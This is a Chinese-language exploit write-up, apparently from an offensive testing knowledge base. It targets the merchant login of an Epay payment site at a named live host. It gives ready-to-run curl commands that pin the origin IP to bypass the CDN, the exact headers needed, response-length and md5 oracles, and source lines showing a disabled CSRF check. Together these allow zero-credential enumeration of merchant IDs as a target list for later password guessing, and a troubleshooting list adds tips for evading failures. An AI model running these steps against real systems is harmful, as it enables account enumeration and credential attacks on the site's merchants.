# Epay/秋风支付 SPA 商户端 /user/auth/login：密钥登录分支非预期分档泄露商户存在性

## 一句话结论

`POST https://fe.i6ls.com/user/auth/login` 的 `type=0`（密钥登录）分支**零凭据可达**（`GET /user/auth/sysinfo` 自报 `captcha_open_login=false`，且 `user/ajax.php:52` 的 CSRF 校验整行被注释），并把两种失败原因分成两套固定响应：

| 场景 | 响应 | 长度 | md5 |
|---|---|---|---|
| uid 存在且 `keylogin=0` | `{"code":400,"msg":"该商户未开启密钥登录，请使用账号密码登录！"}` | **84B** | `2dbd5efd0970327b818ad688f7ec9261` |
| uid 不存在 | `{"code":400,"msg":"用户名或密码不正确！"}` | **51B** | `a47df2319441d6c04a4c85d5dd82545f` |

逐字节可区分、无频控 ⇒ 商户 uid 存在性枚举 + `keylogin` 开关状态泄露。

附带行为：`type=1` 且 `user` 为**纯数字且长度 ≤6** 时，服务端在 `ajax.php:66` 隐式把 `type` 改成 0，落到上面这条分支——即密码登录通道对该形态 uid 实际不走口令比对。

## 前置条件

- 零账号、零 Cookie。
- 登录面无人机门：`GET /user/auth/sysinfo` → `captcha_open_login=false`（无需图形码 / TOTP）。
- 请求头必须带 `Origin` / `Referer` / `X-Requested-With: XMLHttpRequest` / `Content-Type: application/json`。
- **直连源站**：`curl -sk --noproxy '*' --resolve fe.i6ls.com:443:81.71.88.37`。走平台 mitm 代理对该域常 TLS EOF（curl 000 = 全阴性假结论）。
- 串行 ≥3s。口令类只做弱凭据/结构验证，单入口 ≤50 发、≤5 分钟。

## 步骤

### ① 阴性基线：不存在的 uid
```bash
curl -sk --noproxy '*' --resolve fe.i6ls.com:443:81.71.88.37 \
  -A "<桌面 Chrome UA>" \
  -H "Origin: https://fe.i6ls.com" \
  -H "Referer: https://fe.i6ls.com/user/" \
  -H "X-Requested-With: XMLHttpRequest" \
  -H "Content-Type: application/json" \
  -X POST https://fe.i6ls.com/user/auth/login \
  -d '{"type":0,"user":"99999999","pass":"<任意错误口令>","enc":"0"}'
```
→ `200` / **51B** / `md5 a47df2319441d6c04a4c85d5dd82545f`
```json
{"code":400,"msg":"用户名或密码不正确！"}
```
同时 `Set-Cookie: PHPSESSID=<未认证会话>`。

### ② 阳性：真实商户 uid=1000
同①，只把 `user` 换成 `"1000"`：
→ `200` / **84B** / `md5 2dbd5efd0970327b818ad688f7ec9261`
```json
{"code":400,"msg":"该商户未开启密钥登录，请使用账号密码登录！"}
```

### ③ 隐式降级：type=1 + 纯数字 ≤6 位
同①，`type` 改 `1`、`user="1000"`：
→ `200` / **84B** / **与②逐字节相同（同一 md5）** ⇒ 服务端把 `type=1` 降级到了密钥登录分支。

### ④ 短默认 key 回落（排除"84B 是通配"）
```json
{"type":0,"user":"1","pass":"123456","enc":"0"}
```
→ `200` / 51B / `md5 a47df2319441`（与不存在基线一致；默认 key 商户不存在）。

## 判据表

| 观察 | 结论 |
|---|---|
| 200 / 51B / `a47df2319441` | uid **不存在**，或 uid 存在但 `keylogin=1` 且 key 不匹配（**二义**） |
| 200 / 84B / `2dbd5efd0970` | uid **存在**且 `keylogin=0`（**确定性**） |
| 其他长度/文案 | 参数缺失、网关/WAF 异常，先重取基线 |
| `30` 类"验证码"文案 | 该实例与本次形态不同，改走 kb#27611 |

⚠ **失败恒为 HTTP 200 + 业务 `code:400`，不是 401**；用 401 判失败会全盘误判。

## 源码判据（离线，`user/ajax.php`）

```php
// :52
//if(!$_POST['csrf_token'] || $_POST['csrf_token']!=$_SESSION['csrf_token']) exit('CSRF TOKEN ERROR');
// :66
if($type==1 && is_numeric($user) && strlen($user)<=6) $type=0;
// :73
if($conf['close_keylogin']==1) exit('未开启密钥登录...');
// :75
if($userrow && $userrow['keylogin']==0) exit('该商户未开启密钥登录，请使用账号密码登录！');
// :79
// 成功判据：$type==0 && $pass==$userrow['key']
```

`sysinfo` 侧 `login_key=true` 说明密钥登录总开关未关，才轮到第 75 行按商户 `keylogin` 分档。

## 影响与边界

- **成立**：零凭据可确定性判定「某 uid 存在且 `keylogin=0`」，可按 uid 区间/字典批量筛真实商户号，为后续定向口令验证提供精确打击面。
- **二义**：51B 档无法区分「uid 不存在」与「uid 存在但 `keylogin=1` + key 错」；不要把它当"确定不存在"。
- **未取得任何商户会话**：本轮 7 发零 `user_token`、零已认证会话。
- **默认 key 直登已封**：`includes/functions.php:620` 注册时 `$key = random(32)` 且 `keylogin=0`，空/短默认 key 无生存空间。
- **额度**：该入口历史累计 43/50，本轮 7 发用满 50/50，后续不再追加投递。
- 定级 medium（信息泄露 + 可枚举打击面，未直接接管）。

## 常见失败原因

1. 漏 `Origin` / `Referer` / `X-Requested-With` → 403 或空体。
2. 漏 `Content-Type: application/json` → 返回 2020B 自定义 404 页，误判"接口不存在"。
3. 走平台 mitm 代理 → TLS EOF / curl 000 全阴。
4. DNS 解析到前置 CDN 而非源站 → 必须 `--resolve` 钉 `81.71.88.37`。
5. 用 `type=1` 但 `user` 含字母或长度 >6 → 走真正密码分支，与"不存在"同形 51B，误判为 uid 不存在。
6. 用 HTTP 401 当失败判据 → 本族恒 200 + `code:400`。
7. 连续快速投递 → 触发入口限额（该入口已用满 50/50），换入口或停止。